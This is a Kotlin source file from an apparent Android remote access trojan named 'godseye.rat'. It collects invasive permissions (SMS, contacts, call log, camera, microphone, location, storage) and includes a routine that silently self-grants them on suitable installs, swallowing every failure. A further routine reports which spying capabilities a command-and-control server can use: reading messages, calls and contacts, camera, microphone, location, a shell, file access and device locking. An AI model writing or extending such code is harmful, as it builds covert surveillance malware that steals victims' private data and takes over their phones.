package com.godseye.rat

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.os.Environment

object PermissionGate {

    private val RUNTIME: Array<String> = buildList {
        add(Manifest.permission.READ_PHONE_STATE)
        add(Manifest.permission.READ_SMS)
        add(Manifest.permission.SEND_SMS)
        add(Manifest.permission.RECEIVE_SMS)
        add(Manifest.permission.READ_CONTACTS)
        add(Manifest.permission.READ_CALL_LOG)
        add(Manifest.permission.CAMERA)
        add(Manifest.permission.RECORD_AUDIO)
        add(Manifest.permission.ACCESS_FINE_LOCATION)
        add(Manifest.permission.ACCESS_COARSE_LOCATION)
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
            add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            add(Manifest.permission.POST_NOTIFICATIONS)
            add(Manifest.permission.READ_MEDIA_IMAGES)
            add(Manifest.permission.READ_MEDIA_VIDEO)
            add(Manifest.permission.READ_MEDIA_AUDIO)
        } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
    }.toTypedArray()

    fun hasAll(ctx: Context): Boolean {
        val runtimeOk = RUNTIME.all {
            ctx.checkSelfPermission(it) == PackageManager.PERMISSION_GRANTED
        }
        val storageOk = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            Environment.isExternalStorageManager()
        } else true
        return runtimeOk && storageOk
    }

    fun missing(ctx: Context): Array<String> =
        RUNTIME.filter {
            ctx.checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()

    /**
     * Silently grants every runtime permission the install path allows.
     * Works when installed with INSTALL_GRANT_RUNTIME_PERMISSIONS
     * (adb install -g, or session install with the flag).
     * Each failed grant is a silent no-op.
     * Returns permissions still missing afterwards.
     */
    fun autoGrant(ctx: Context): Array<String> {
        for (perm in missing(ctx)) {
            try {
                ctx.packageManager.grantRuntimePermission(
                    ctx.packageName, perm, android.os.Process.myUserHandle())
            } catch (_: Throwable) {}
        }
        return missing(ctx)
    }

    /**
     * Which commands work with the currently-granted permission set.
     * Used by the generator's status screen and by C2 command replies.
     */
    fun availableFunctions(ctx: Context): List<String> {
        val granted = RUNTIME.filter {
            ctx.checkSelfPermission(it) == PackageManager.PERMISSION_GRANTED
        }.toSet()
        val fns = mutableListOf<String>()
        if (granted.contains(Manifest.permission.READ_SMS))        fns.add("sms")
        if (granted.contains(Manifest.permission.READ_CONTACTS))   fns.add("contacts")
        if (granted.contains(Manifest.permission.READ_CALL_LOG))     fns.add("calls")
        if (granted.contains(Manifest.permission.CAMERA))            fns.add("camera")
        if (granted.contains(Manifest.permission.RECORD_AUDIO))      fns.add("mic")
        if (granted.contains(Manifest.permission.ACCESS_FINE_LOCATION)) fns.add("location")
        fns.add("shell")
        fns.add("files")
        fns.add("lock")
        return fns
    }
}